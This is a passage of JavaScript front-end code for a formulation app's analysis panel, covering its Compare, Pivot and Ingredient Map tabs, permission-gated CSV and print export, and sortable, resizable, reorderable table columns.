var flMsg = typeof flMsg === 'function' ? flMsg : function flMsg(key, vars, fallback) {
  if (!key) return fallback || '';
  try {
    const rt = typeof window !== 'undefined' ? window.FL_I18N : null;
    if (rt && typeof rt.flMsg === 'function') return rt.flMsg(key, vars, fallback);
  } catch (_) { /* fall through */ }
  return fallback || '';
};
// ============================================================
// FORMULA ANALYSIS PANEL (extracted from formulations.js)
// ------------------------------------------------------------
// Overlay panel that opens above the Formulations list, with three
// tabs:
//   - Pivot: aggregate counts/sums by status, type, project, …
//   - Ingredient Map: which ingredients appear in which formulas
//   - Compare: side-by-side comparison of N selected formulas with
//     transpose, diff-only, column picker, drag-reorder, CSV / DOE
//     matrix export, "send to DOE Matrix"
//
// State vars used (_fAnalysisOpen, _fAnalysisTab, _fCompare*, etc.)
// stay in formulations.js — they're declared at module top and
// accessible to this file via the global scope since each script tag
// shares the same window namespace.
//
// formBulkAnalyze() in formulations.js calls _setAnalysisOpen()
// defined here; the call resolves at click-time, by which point
// both files have loaded. Loaded AFTER formulations.js in index.html.
// ============================================================

// FORMULA ANALYSIS PANEL
// ============================================================
function _setAnalysisOpen(open) {
  _fAnalysisOpen = open;
  if (open) _fComparePillsAutoApplied = false;   // re-apply the smart collapse default on (re)open
  if (open) _fAnalysisScope = 'selected';        // arriving with a selection scopes Pivot/Map to it
  // Any open/close through this path clears the "opened from the Analyze overlay"
  // tag so a later normal (from-the-list) compare's Back can't misfire the
  // return-to-DOE-Matrix branch. The AI overlay path re-sets it AFTER this call.
  window._fAnalysisFromOverlay = false;
  const btn   = document.getElementById('formula-analyze-btn');
  const panel = document.getElementById('formula-analysis-panel');
  const table = document.getElementById('form-table-card');
  if (btn) {
    btn.innerHTML = open ? '<span class="fl-cross" aria-hidden="true" style="width:10px;height:10px;margin-right:5px"></span>' + flMsg('ui.fma.close_analysis', null, "Close Analysis") : '<img class="svg-icon" src="icns-svg/menu-bar/doe-matrix.svg?v=582941cd3e" alt=""> ' + flMsg('ui.formula.analyze', null, "Analyze");
    btn.className   = (open ? 'btn btn-primary' : 'btn btn-secondary') + ' fl-viewer-ok';   // read-only members must be able to close it
  }
  if (table) table.style.display = open ? 'none' : '';
  // Hide the list's own Export ▾ (whole-list CSV / Print) while analyzing — the
  // panel has its own scoped CSV per tab, so two export controls is confusing.
  // Mirrors the Batches analyzer (_batchCompareToggleListExport).
  const listExport = document.querySelector('.form-list-export');
  if (listExport) listExport.style.display = open ? 'none' : 'inline-flex';
  // The library-wide Design Space button ignores the picks, so beside Close
  // Analysis it read as acting on them (Jun, 2026-09-25). Hidden while the
  // panel is open; Formula Compare has its own picks-aware Design Space.
  const dsBtn = document.getElementById('formula-ds-btn');
  if (dsBtn) dsBtn.style.display = open ? 'none' : '';
  if (!panel) return;
  if (open) {
    // The list (and its bulk bar) hides under the panel, so drop the bar's
    // bottom runway with it; closing re-runs _bulkUpdateBar, which restores it.
    document.querySelectorAll('.fl-bulk-runway').forEach(el => el.classList.remove('fl-bulk-runway'));
    panel.style.display = '';
    // Building the analysis panel (compare tables / pivot / ingredient map) can
    // be heavy across many formulas — show the Working banner and paint it
    // before the blocking render. Immediate UI bits (button label, table hide)
    // above stay synchronous so the toggle feels instant.
    const _renderPanel = () => { panel.innerHTML = _analysisShellHtml(); _renderAnalysisTab(_fAnalysisTab); };
    if (typeof withWorkingSync === 'function') withWorkingSync(_renderPanel, flMsg('ui.fma.analyzing', null, "Analyzing…"));
    else _renderPanel();
  } else {
    panel.style.display = 'none';
    // Re-show the list with its selection intact: re-check boxes from the source
    // of truth (_fCompareIds) and re-paint the selection outline, since the list
    // DOM was hidden while analyzing and may have been re-rendered underneath.
    const tbody = document.getElementById('form-tbody');
    if (tbody) {
      const sel = new Set(_fCompareIds);
      tbody.querySelectorAll('.bulk-row-cb').forEach(cb => { cb.checked = sel.has(cb.value); });
      if (typeof _bulkSyncRowSel === 'function') _bulkSyncRowSel(tbody);
      if (typeof _bulkUpdateBar === 'function') _bulkUpdateBar('form-tbody');
    }
    // Cards view has its own bar; refresh it too so its bottom runway returns.
    if (document.getElementById('bulk-bar-form-visual-region') && typeof _bulkUpdateBar === 'function') _bulkUpdateBar('form-visual-region');
    // Back on the list: bring the picks into view and flash them (Jun,
    // 2026-09-25) — they were often far down a 200-row list, scrolled away.
    requestAnimationFrame(() => _formRevealSelection());
  }
}

// Scroll the Formulas list (table, cards or group view) to the first selected
// formula and flash every selected one that is rendered. No-op with no picks.
function _formRevealSelection() {
  const ids = new Set(_fCompareIds || []);
  if (!ids.size) return;
  const hits = [...document.querySelectorAll('#form-tbody tr[data-row-id], #form-visual-region [data-row-id]')]
    .filter(el => ids.has(el.getAttribute('data-row-id')) && el.offsetParent);
  if (!hits.length) return;
  hits[0].scrollIntoView({ block: 'center' });
  if (typeof flPaintRowFlash === 'function' && typeof FL_RETURN_FLASH !== 'undefined')
    hits.forEach(el => flPaintRowFlash(el, FL_RETURN_FLASH, 'background-color 0.6s', 1600));
}

function toggleFormulaAnalysis() {
  _setAnalysisOpen(!_fAnalysisOpen);
}

function _analysisShellHtml() {
  const tabs = [
    { id: 'compare',     label: '<span class="fl-compare" aria-hidden="true"></span> ' + flMsg('ui.test.compare', null, "Compare") },
    { id: 'pivot',       label: '<span class="fl-columns" aria-hidden="true"></span> ' + flMsg('ui.ppiv.print_subject', null, "Pivot") },
    { id: 'ingredients', label: flMsg('ui.fma.tab_ingmap', null, "Ingredient Map") },
  ];
  return `<div class="card an-card">
    <div class="card-header" style="gap:12px;flex-wrap:wrap">
      <h2 style="font-size:15px"><img class="svg-icon" src="icns-svg/menu-bar/doe-matrix.svg?v=582941cd3e" alt=""> ${flMsg('ui.fma.title', null, "Formula Analysis")}<button class="ai-help-btn" onclick="_aiAskInline('What does the Formula Analysis panel show? Explain its three tabs, Compare, Pivot and Ingredient Map, and when to use each.')" title="Ask AI to explain Formula Analysis">${flMsg('ui.ai.explain', null, "✦ Explain")}</button>${flInfoKeyBtnHtml(flMsg('ui.fma.about', null, "About Formula Analysis"), [
        [flMsg('ui.test.compare', null, "Compare"), 'The formulas side by side, row by row.'],
        [flMsg('ui.ppiv.print_subject', null, "Pivot"), 'One value summed or averaged by a field.'],
        [flMsg('ui.fma.tab_ingmap', null, "Ingredient Map"), 'Which formulas use which ingredients.'],
      ])}</h2>
      <div style="flex:1;min-width:0"><span class="fl-seg-group" role="group" aria-label="${flMsg('ui.ta.aria', null, "Analysis")}">
        ${tabs.map(t => `<button type="button" class="fl-seg fa-tab${_fAnalysisTab===t.id?' on':''}" aria-pressed="${_fAnalysisTab===t.id}" data-tab="${t.id}" onclick="switchAnalysisTab('${t.id}')">${t.label}</button>`).join('')}
      </span></div>
      <div id="fa-header-actions" data-keep-selection style="display:flex;gap:6px;align-items:center;flex-wrap:wrap;justify-content:flex-end">${_faHeaderActionsHtml()}</div>
    </div>
    <div id="analysis-content"></div>
  </div>`;
}

// Print the active Analysis tab (Compare's tables + viz, Pivot's table, Ingredient Map's table): one button for all three.
function printAnalysis() {
  if (typeof flExportAllowed === 'function' && !flExportAllowed('bulk', 'a print of Formula Analyze', { records: _faExportRecs(), format: 'print' })) return;   // what members can take out (0114); EX1
  // The tab's content, cleaned as a report copies it, from a hidden frame: printing the app page turned the screen
  // into a full-page copy behind the print dialog (29 Nov).
  const root = document.getElementById('analysis-content');
  if (!root) return;
  const tabLbl = { compare: flMsg('ui.test.compare', null, "Compare"), pivot: flMsg('ui.ppiv.print_subject', null, "Pivot"), ingredients: flMsg('ui.fma.tab_ingmap', null, "Ingredient Map") }[_fAnalysisTab] || flMsg('ui.ta.aria', null, "Analysis");
  flPlainPrint({ title: flMsg('ui.fma.title', null, "Formula Analysis"), subject: tabLbl, html: flViewReportCloneHtml(root), records: _faExportRecs() });
}

// The title row's right end is per tab (build 31e). Compare: its hand-offs,
// Export ▾ (CSV / DOE CSV / Branded PDF / Print this view) and Ask AI, which
// used to fill a second toolbar row. Pivot / Ingredient Map: CSV + Print / PDF.
function _faHeaderActionsHtml() {
  if (_fAnalysisTab === 'compare') return (typeof _compareHeaderActionsHtml === 'function') ? _compareHeaderActionsHtml() : '';
  return `<button class="btn btn-secondary btn-sm" id="fa-header-csv" onclick="_faExportCSV()" data-tip="Export the current tab as CSV"><img class="dl-icon" src="icns-svg/actions/export.svg?v=a571b71cd4" alt=""> CSV</button>
      <button class="btn btn-secondary btn-sm btn-print" onclick="printAnalysis()" data-tip="Print this view as it appears on screen"><img class="print-icon" src="icns-svg/actions/printer.svg?v=c22bc95dcb" alt=""> Print / PDF</button>`;
}
function _faRefreshHeaderActions() {
  const el = document.getElementById('fa-header-actions');
  if (el) el.innerHTML = _faHeaderActionsHtml();
}
function switchAnalysisTab(tab) {
  _fAnalysisTab = tab;
  document.querySelectorAll('.fa-tab').forEach(b => { const on = b.dataset.tab === tab; b.classList.toggle('on', on); b.setAttribute('aria-pressed', String(on)); });
  _faRefreshHeaderActions();
  _renderAnalysisTab(tab);
}

// EX1 (dogfooding 26 Nov: a QA reviewer exported two restricted formulas' comparison): the formulas an Analyze export
// takes out, so the gate sees a restricted project's wall. Pivot: group totals only, no record in it.
function _faExportRecs(tab) {
  tab = tab || _fAnalysisTab;
  if (tab === 'compare') return _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
  if (tab === 'ingredients') return _faScopedFormulas();
  return [];
}
// Tab-aware CSV export for the header button (Pivot / Ingredient Map).
function _faExportCSV() {
  if (typeof flExportAllowed === 'function' && !flExportAllowed('bulk', 'a CSV from Formula Analyze', { records: _faExportRecs(), format: 'CSV' })) return;   // what members can take out (0114); EX1
  if (_fAnalysisTab === 'pivot' && typeof exportPivotCSV === 'function') exportPivotCSV();
  else if (_fAnalysisTab === 'ingredients' && typeof exportIngredientMapCSV === 'function') exportIngredientMapCSV();
}

function _renderAnalysisTab(tab) {
  const el = document.getElementById('analysis-content');
  if (!el) return;
  // Pivot / Ingredient Map fill the panel height (flex); Compare keeps the
  // scrolling-panel model (its viz chart below the table needs its own room).
  const panel = document.getElementById('formula-analysis-panel');
  if (panel) panel.classList.toggle('fa-fill', tab !== 'compare');
  // Same-tab repaints (value mode, chart options) keep their scroll position;
  // switching tabs starts at the top.
  const keepScroll = (el.dataset.faTab === tab) ? flScrollSnapshot(el) : () => {};
  el.dataset.faTab = tab;
  if      (tab === 'pivot')       { el.innerHTML = _pivotHtml(); _enableAnalysisTable('pivot-table-el'); keepScroll(); }
  else if (tab === 'ingredients') { el.innerHTML = _ingredientMapHtml(); _enableAnalysisTable('ingmap-table-el'); keepScroll(); }
  else if (tab === 'compare')   {
    // Rebuilding #analysis-content recreates the #compare-table-wrap scroll box,
    // which resets its scrollLeft/scrollTop — so a Compare toggle (diff-only,
    // origin-only, %/abs, hide/show columns, pill collapse) would snap a scrolled
    // wide grid back to the top-left. Capture + restore across the rebuild.
    // On a fresh tab switch there is no prior wrap, so it correctly starts at top.
    const prev = document.getElementById('compare-table-wrap');
    const sx = prev ? prev.scrollLeft : 0, sy = prev ? prev.scrollTop : 0;
    el.innerHTML = _compareHtml(); _applyCompareResize(); _fCompareMountViz();
    if (sx || sy) requestAnimationFrame(() => requestAnimationFrame(() => {
      const next = document.getElementById('compare-table-wrap');
      if (next) { next.scrollLeft = sx; next.scrollTop = sy; }
    }));
  }
}

// ---- Scope (Selected vs All) for the whole-dataset tabs ----
// Pivot and Ingredient Map aggregate a set of formulas. This returns that set:
// the current selection when scope is 'selected' AND something is selected,
// otherwise every formula. (Compare is always selection-scoped and does not use
// this.) An empty selection always falls back to All so the tabs are never blank.
function _faScopedFormulas() {
  const sel = Array.isArray(_fCompareIds) ? _fCompareIds : [];
  if (_fAnalysisScope !== 'selected' || !sel.length) return db.formulations;
  const idSet = new Set(sel);
  return db.formulations.filter(f => idSet.has(f.id));
}
// Segmented Selected(N) / All toggle for the Pivot / Ingredient Map toolbars.
// Renders nothing when no formula is selected (there's only one meaningful
// scope then, and the tab already shows the whole library).
function _faScopeToggleHtml() {
  const n = Array.isArray(_fCompareIds) ? _fCompareIds.length : 0;
  if (!n) return '';
  const scoped = _fAnalysisScope === 'selected';
  const total = db.formulations.length;
  return `<div class="fl-seg-group sm" role="group" aria-label="${flMsg('ui.fma.scope_aria', null, "Analysis scope")}" style="display:inline-flex;margin:0" title="Scope these aggregates to your ${n} selected formula${n===1?'':'s'} or the whole library.">
    <button class="fl-seg${scoped?' on':''}" onclick="_faSetScope('selected')" style="white-space:nowrap">${flMsg('ui.fma.scope_selected', { n: n }, "Selected ({{n}})")}</button>
    <button class="fl-seg${scoped?'':' on'}" onclick="_faSetScope('all')" style="white-space:nowrap">${flMsg('ui.fma.scope_all', { n: total }, "All formulas ({{n}})")}</button>
  </div>`;
}
function _faSetScope(scope) {
  if (scope !== 'selected' && scope !== 'all') return;
  if (_fAnalysisScope === scope) return;
  _fAnalysisScope = scope;
  // Rebuild the active tab (toolbar toggle state + aggregates). Pivot's group-by
  // / metric are held in _fPivotGroupBy/_fPivotMetric, so they survive the rebuild.
  if (typeof _renderAnalysisTab === 'function') _renderAnalysisTab(_fAnalysisTab);
}

// ---- Generic sort + column-resize for the Pivot / Ingredient Map tables ----
// (Compare has its own richer version with reorder + frozen Field column.)
// Index-based and DOM-based so it needs no per-table data model: sorting
// reorders the existing <tbody> rows (a pivot Total lives in <tfoot>, so it
// stays put), and resizing stores px widths by column index. Re-invoked on
// every (re)render of those tables, re-applying the remembered sort + widths.
let _faTableSort = {};      // { tableId: { col: Number, dir: 'asc'|'desc' } }
let _faTableWidths = {};    // { tableId: { colIndex: widthPx } }

function _enableAnalysisTable(tableId) {
  const table = document.getElementById(tableId);
  if (!table) return;
  const ths = Array.from(table.querySelectorAll('thead th'));

  const applyColWidth = (idx, w) => {
    const px = w + 'px';
    if (ths[idx]) { ths[idx].style.width = px; ths[idx].style.minWidth = px; ths[idx].style.maxWidth = px; }
    table.querySelectorAll('tbody tr').forEach(tr => {
      const td = tr.children[idx];
      if (td) { td.style.maxWidth = px; td.style.overflow = 'hidden'; td.style.textOverflow = 'ellipsis'; td.style.whiteSpace = 'nowrap'; }
    });
  };
  const stored = _faTableWidths[tableId] || {};
  Object.keys(stored).forEach(idx => applyColWidth(+idx, stored[idx]));

  ths.forEach((th, idx) => {
    th.style.position = th.style.position || 'relative';
    th.style.cursor = 'pointer';
    th.style.userSelect = 'none';
    // Resize handle (drag the right edge).
    if (!th.querySelector('.col-rh')) {
      const h = document.createElement('span');
      h.className = 'col-rh';
      h.title = (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.attr.title.5b4dcef2e2", { defaultValue: "Drag to resize column width" }) : ('Drag to resize column width'));
      th.appendChild(h);
      h.addEventListener('click', e => { e.stopPropagation(); e.preventDefault(); });
      h.addEventListener('mousedown', e => {
        e.stopPropagation(); e.preventDefault();
        const startX = e.clientX, startW = th.offsetWidth;
        let moved = false;
        const onMove = ev => {
          moved = true;
          const w = Math.max(40, startW + ev.clientX - startX);
          applyColWidth(idx, w);
          (_faTableWidths[tableId] = _faTableWidths[tableId] || {})[idx] = w;
        };
        const onUp = () => {
          // Same guard as Compare: a resize drag's trailing click mustn't sort.
          if (moved) window._colResizeJustEnded = Date.now();
          document.removeEventListener('mousemove', onMove);
          document.removeEventListener('mouseup', onUp);
        };
        document.addEventListener('mousemove', onMove);
        document.addEventListener('mouseup', onUp);
      });
    }
    // Click-to-sort.
    if (!th.dataset.faSortBound) {
      th.dataset.faSortBound = '1';
      th.addEventListener('click', () => {
        if (window._colResizeJustEnded && (Date.now() - window._colResizeJustEnded) < 400) { window._colResizeJustEnded = 0; return; }
        const cur = _faTableSort[tableId];
        const dir = (cur && cur.col === idx && cur.dir === 'asc') ? 'desc' : 'asc';
        _faTableSort[tableId] = { col: idx, dir };
        _faSortRows(table, idx, dir);
        _faSortArrows(table, idx, dir);
      });
    }
  });

  // Re-apply the remembered sort + arrows after a re-render.
  const s = _faTableSort[tableId];
  if (s) { _faSortRows(table, s.col, s.dir); _faSortArrows(table, s.col, s.dir); }
  else _faSortArrows(table, -1, 'asc');
}

function _faSortRows(table, col, dir) {
  const tbody = table.querySelector('tbody');
  if (!tbody) return;
  const rows = Array.from(tbody.querySelectorAll(':scope > tr'));
  const cellText = tr => (tr.children[col] ? tr.children[col].textContent.trim() : '');
  rows.sort((a, b) => {
    const va = cellText(a), vb = cellText(b);
    const na = parseFloat(va), nb = parseFloat(vb);   // parseFloat: "100.0%"→100, names→NaN
    const cmp = (!isNaN(na) && !isNaN(nb)) ? na - nb : va.localeCompare(vb, undefined, { numeric: true, sensitivity: 'base' });
    return dir === 'asc' ? cmp : -cmp;
  });
  rows.forEach(r => tbody.appendChild(r));
}

function _faSortArrows(table, col, dir) {
  table.querySelectorAll('thead th').forEach((th, i) => {
    let ic = th.querySelector('.fa-sort-ic');
    if (!ic) { ic = document.createElement('span'); ic.className = 'fa-sort-ic'; th.appendChild(ic); }
    ic.innerHTML = (i === col) ? sortIndicatorHtml(dir === 'asc' ? 'asc' : 'desc') : '';
  });
}

function _enableCompareResize(table) {
  table.querySelectorAll('thead th').forEach(th => {
    if (th.querySelector('.col-rh')) return;
    const h = document.createElement('span');
    h.className = 'col-rh';
    h.title = (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.attr.title.5b4dcef2e2", { defaultValue: "Drag to resize column width" }) : ('Drag to resize column width'));
    th.appendChild(h);
    // A header cell may be click-to-sort — don't let a resize grab toggle sort.
    h.addEventListener('click', e => { e.stopPropagation(); e.preventDefault(); });
    h.addEventListener('mousedown', e => {
      e.stopPropagation(); e.preventDefault();
      const key = th.dataset.compareCol;
      let moved = false;
      // The header cell is draggable (column reorder). HTML5 dragstart fires
      // even when mousedown is stopPropagation'd, so a resize grab would start
      // a "move column" drag instead. Suspend draggability for the resize.
      const wasDraggable = th.draggable;
      th.draggable = false;
      // Freeze EVERY column to its current rendered width and pin the table to
      // its current width. With table-layout:fixed + width:100%, shrinking one
      // column otherwise makes the browser redistribute the freed space back
      // into ALL columns — including those left of the dragged one — which
      // shifts this column's left edge so its right edge (the handle) drifts
      // away from the cursor. Reading every width BEFORE writing any is
      // required: a single write reflows the rest, so interleaving corrupts
      // the snapshot.
      const allThs = Array.from(table.querySelectorAll('thead th'));
      const rendered = allThs.map(t => t.getBoundingClientRect().width);
      allThs.forEach((t, i) => { t.style.width = rendered[i] + 'px'; });
      const startX = e.clientX;
      const startW = th.getBoundingClientRect().width;
      const startTableW = table.getBoundingClientRect().width;
      table.style.width = startTableW + 'px';
      const onMove = e => {
        moved = true;
        const w = Math.max(48, startW + e.clientX - startX);
        th.style.width = w + 'px'; th.style.minWidth = w + 'px';
        // Grow/shrink the table by the same delta so the other columns keep
        // their widths and the dragged edge stays under the pointer.
        table.style.width = (startTableW + (w - startW)) + 'px';
        // Field column: also cap the first-column cells via the injected rule.
        if (key === 'Field') { _fCompareColWidths['Field'] = w; _applyCompareFieldWidth(); }
      };
      const onUp = () => {
        if (key) _fCompareColWidths[key] = Math.round(th.getBoundingClientRect().width);
        if (moved) _persistCompareLayout();
        // Mark the resize end so the trailing click doesn't trigger a sort even
        // when it lands on the th body instead of the handle (drag-left case).
        if (moved) window._colResizeJustEnded = Date.now();
        th.draggable = wasDraggable;
        document.removeEventListener('mousemove', onMove);
        document.removeEventListener('mouseup', onUp);
      };
      document.addEventListener('mousemove', onMove);
      document.addEventListener('mouseup', onUp);
    });
  });
}

// Drag the bottom edge of the header row to set its height (useful when long
// formula names wrap). A grab strip is added to EVERY header cell so the whole
// bottom edge of the row is grabbable — not just the first cell. Dragging sets
// the height on every header cell; persisted in _fCompareHeaderH and re-applied
// on render via the header cells' inline style.
function _enableCompareRowResize(table) {
  const headRow = table.querySelector('thead tr');
  if (!headRow) return;
  const ths = Array.from(headRow.querySelectorAll('th'));
  ths.forEach(cell => {
    if (cell.querySelector('.row-rh')) return;
    const handle = document.createElement('span');
    handle.className = 'row-rh';
    handle.title = (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.attr.title.e105f586e1", { defaultValue: "Drag to resize the header row height" }) : ('Drag to resize the header row height'));
    cell.appendChild(handle);
    handle.addEventListener('click', e => { e.stopPropagation(); e.preventDefault(); });
    handle.addEventListener('mousedown', e => {
      e.stopPropagation(); e.preventDefault();
      const startY = e.clientY;
      const startH = headRow.offsetHeight;
      // Suspend column-reorder dragging on all header cells during the resize
      // (same HTML5-dragstart issue as the column handle).
      const restore = ths.map(t => { const w = t.draggable; t.draggable = false; return [t, w]; });
      const onMove = ev => {
        const ht = Math.max(28, startH + ev.clientY - startY);
        ths.forEach(t => { t.style.height = ht + 'px'; });
      };
      const onUp = () => {
        _fCompareHeaderH = headRow.offsetHeight;
        _persistCompareLayout();
        // The release lands on the Field header's body, off the handle: swallow the sort it would start (Jun, 14 Dec),
        // as the column resize does.
        window._colResizeJustEnded = Date.now();
        restore.forEach(([t, w]) => { t.draggable = w; });
        document.removeEventListener('mousemove', onMove);
        document.removeEventListener('mouseup', onUp);
      };
      document.addEventListener('mousemove', onMove);
      document.addEventListener('mouseup', onUp);
    });
  });
}

function _applyCompareResize() {
  requestAnimationFrame(() => {
    const tbl = document.getElementById('compare-tbl');
    // Add BOTH resize handles before wiring column drag, so the drag setup can
    // see the .col-rh / .row-rh handles and suppress draggability over them.
    if (tbl) { _enableCompareResize(tbl); _enableCompareRowResize(tbl); _enableCompareColDrag(tbl); }
    _applyCompareFieldWidth();   // re-apply the stored Field-column width as a cell cap
  });
}

// The Field column holds long labels (ingredient names), so under the table's
// table-layout:auto a width on the <th> alone is ignored — the column sizes to
// its widest cell. Cap the cells' max-width via an id-scoped style so the
// Field column can actually narrow (labels ellipsis/wrap). Width lives in
// _fCompareColWidths['Field']; cleared → no rule.
function _applyCompareFieldWidth() {
  const w = _fCompareColWidths['Field'];
  const styleId = 'compare-field-w';
  let st = document.getElementById(styleId);
  if (!w) { if (st) st.textContent = ''; return; }
  if (!st) { st = document.createElement('style'); st.id = styleId; document.head.appendChild(st); }
  st.textContent = `#compare-tbl thead th:first-child,#compare-tbl tbody td:first-child:not([colspan]){width:${w}px;min-width:${w}px;max-width:${w}px;}`;
}

function _enableCompareColDrag(table) {
  if (!table) return;
  let dragSrc = null;

  const rerender = () => {
    const forms = _fCompareIds.map(id => db.formulations.find(f => f.id === id)).filter(Boolean);
    const wrap = document.getElementById('compare-table-wrap');
    if (wrap) { wrap.innerHTML = _fCompareTransposed ? _compareTableTransposed(forms) : _compareTableNormal(forms); _applyCompareResize(); }
    // Drag reorders _fCompareIds → the viz items change order too.
    if (typeof vizEngine !== 'undefined' && vizEngine.refresh) vizEngine.refresh();
  };

  table.querySelectorAll('thead th[data-compare-col]').forEach(th => {
    const key = th.dataset.compareCol;
    // First column (Formula / Field label) is fixed — not draggable
    if (key === 'Formula' || key === 'Field') return;
    if (th.dataset.dragInited) return;
    th.dataset.dragInited = '1';
    th.draggable = true;

    // HTML5 drag-and-drop latches the element's `draggable` state at mousedown
    // time, so flipping th.draggable=false *inside* a resize mousedown handler
    // is too late — the browser has already decided to start a "move" drag, and
    // the column reorders instead of resizing. (The fixed Field column escapes
    // this only because it's never draggable.) The robust fix: turn off
    // draggability whenever the pointer is over a resize handle (column width or
    // row height) and restore it on leave — so a grab on a handle is always a
    // clean resize, while a grab on the cell body still reorders.
    th.querySelectorAll('.col-rh, .row-rh').forEach(handle => {
      handle.addEventListener('mouseenter', () => { th.draggable = false; });
      handle.addEventListener('mouseleave', () => { th.draggable = true; });
    });

    th.addEventListener('dragstart', e => {
      dragSrc = th;
      e.dataTransfer.effectAllowed = 'move';
      e.dataTransfer.setData('text/plain', key);
      setTimeout(() => { if (dragSrc) dragSrc.style.opacity = '0.4'; }, 0);
    });
    th.addEventListener('dragend', () => {
      if (dragSrc) dragSrc.style.opacity = '';
      table.querySelectorAll('thead th').forEach(t => t.classList.remove('col-drag-over'));
      dragSrc = null;
    });
    th.addEventListener('dragover', e => {
      e.preventDefault();
      if (!dragSrc || dragSrc === th) return;
      e.dataTransfer.dropEffect = 'move';
      table.querySelectorAll('thead th').forEach(t => t.classList.remove('col-drag-over'));
      th.classList.add('col-drag-over');
    });
    th.addEventListener('dragleave', () => th.classList.remove('col-drag-over'));
    th.addEventListener('drop', e => {
      e.preventDefault();
      table.querySelectorAll('thead th').forEach(t => t.classList.remove('col-drag-over'));
      if (!dragSrc || dragSrc === th) return;

      // Insert before or after based on mouse x position
      const rect = th.getBoundingClientRect();
      th.parentNode.insertBefore(dragSrc, e.clientX > rect.left + rect.width / 2 ? th.nextSibling : th);

      // Derive new order from DOM and persist
      const allThs = Array.from(table.querySelectorAll('thead th[data-compare-col]'));
      if (_fCompareTransposed) {
        _fCompareColOrder = allThs.map(t => t.dataset.compareCol).filter(c => c && c !== 'Formula');
      } else {
        // Normal view: formula column headers; reorder _fCompareIds
        const orderedIds = allThs
          .map(t => t.dataset.compareCol)
          .filter(c => c && c.startsWith('__form_'))
          .map(c => c.replace('__form_', ''))
          .filter(id => _fCompareIds.includes(id));
        _fCompareIds = [...orderedIds, ..._fCompareIds.filter(id => !orderedIds.includes(id))];
      }
      _persistCompareLayout();   // save the new field-column order (transposed)

      rerender();
    });
  });
}

// ---- Pivot Table ----
// Value-picker options, grouped for the dropdown (order + optgroup headings).
// Mirrors the Batches pivot's Output / Cost / Activity grouping.
const _FP_METRIC_GROUPS = [
  ['Output',   [['count', flMsg('ui.fma.m_count', null, "Count (Formulas)")], ['avg_ing', flMsg('ui.fma.m_avg_ing', null, "Avg Ingredients")], ['avg_steps', flMsg('ui.fma.m_avg_steps', null, "Avg Steps")]]],
  ['Cost',     [['avg_cost', flMsg('ui.fma.m_avg_cost', null, "Avg Cost / kg")]]],
  ['Activity', [['total_samples', flMsg('ui.fma.m_tot_samples', null, "Total Samples")], ['total_batches', flMsg('ui.fma.m_tot_batches', null, "Total Batches")]]],
];
function _pivotHtml() {
  const sel = (g, v) => g === v ? ' selected' : '';
  return `
    <div style="padding:14px 18px;border-bottom:1px solid var(--border);display:flex;gap:16px;align-items:center;flex-wrap:wrap;background:var(--dk-subtle, #fafafa)">
      <div style="display:flex;align-items:center;gap:8px">
        <label style="font-size:13px;font-weight:500;color:var(--text-muted);white-space:nowrap">${flMsg('ui.tpl.group_by', null, "Group by")}</label>
        <select id="pivot-groupby" style="padding:5px 10px;border:1px solid var(--border);border-radius:10px;font-size:13px" onchange="renderPivotTable()">
          <option value="status"${sel(_fPivotGroupBy,'status')}>${flMsg('ui.col.status', null, "Status")}</option>
          <option value="type"${sel(_fPivotGroupBy,'type')}>${flMsg('ui.col.type', null, "Type")}</option>
          <option value="project"${sel(_fPivotGroupBy,'project')}>${flMsg('ui.col.project', null, "Project")}</option>
          <option value="family"${sel(_fPivotGroupBy,'family')}>${flMsg('ui.col.family', null, "Family")}</option>
          <option value="owner"${sel(_fPivotGroupBy,'owner')}>${flMsg('ui.col.owner', null, "Owner")}</option>
          <option value="regulatoryCategory"${sel(_fPivotGroupBy,'regulatoryCategory')}>${flMsg('ui.fma.reg_category', null, "Regulatory Category")}</option>
          <option value="version"${sel(_fPivotGroupBy,'version')}>${flMsg('ui.col.version', null, "Version")}</option>
          ${(() => { const cfs = _fPivotCustomFieldNames(); return cfs.length ? `<optgroup label="${flMsg('ui.audit.field.custom_fields', null, "Custom fields")}">${cfs.map(n => `<option value="cf:${esc(n)}"${sel(_fPivotGroupBy, 'cf:' + n)}>${esc(n)}</option>`).join('')}</optgroup>` : ''; })()}
        </select>
      </div>
      <div style="display:flex;align-items:center;gap:8px">
        <label style="font-size:13px;font-weight:500;color:var(--text-muted);white-space:nowrap">${flMsg('ui.col.value', null, "Value")}</label>
        <select id="pivot-metric" style="padding:5px 10px;border:1px solid var(--border);border-radius:10px;font-size:13px" onchange="renderPivotTable()">
          ${_FP_METRIC_GROUPS.filter(([g]) => !(g === 'Cost' && (typeof flCostHidden === 'function' && flCostHidden()))).map(([g, items]) => `<optgroup label="${g === 'Output' ? flMsg('ui.fma.grp_output', null, "Output") : g === 'Cost' ? flMsg('ui.col.cost', null, "Cost") : flMsg('ui.tour.more.activity.title', null, "Activity")}">${items.map(([k, l]) => `<option value="${k}"${sel(_fPivotMetric, k)}>${l}</option>`).join('')}</optgroup>`).join('')}
        </select>
      </div>
      ${_faScopeToggleHtml()}
    </div>
    <div id="pivot-result" class="fa-scroll">${_computePivot(_fPivotGroupBy, _fPivotMetric)}</div>`;
}

function renderPivotTable() {
  const g = document.getElementById('pivot-groupby')?.value || 'status';
  const m = document.getElementById('pivot-metric')?.value  || 'count';
  _fPivotGroupBy = g; _fPivotMetric = m;   // persist so scope/tab re-renders keep them
  const el = document.getElementById('pivot-result');
  if (el) { el.innerHTML = _computePivot(g, m); _enableAnalysisTable('pivot-table-el'); }
}

// Drill from a Pivot group key into the formula list, filtered to that group.
// Mirrors the Batches pivot drill: reset the list's status/type/project filters,
// apply the drilled one, close the Analysis panel, and re-render the list.
function _fpDrillDown(groupBy, key) {
  if (!['status', 'type', 'project'].includes(groupBy)) return;
  if (typeof _formFilters === 'undefined' || !_formFilters[groupBy]) return;
  _formFilters.status.clear(); _formFilters.type.clear(); _formFilters.project.clear();
  _formFilters[groupBy].add(key);
  if (typeof _formFilterRowVisible !== 'undefined') _formFilterRowVisible = true;
  if (typeof _persistFormFilters === 'function') _persistFormFilters();
  _setAnalysisOpen(false);   // closes the panel, restores the list + its Export ▾
  const wrap = document.getElementById('form-filter-row');
  if (wrap && typeof _formFilterRowHtml === 'function') wrap.outerHTML = _formFilterRowHtml();
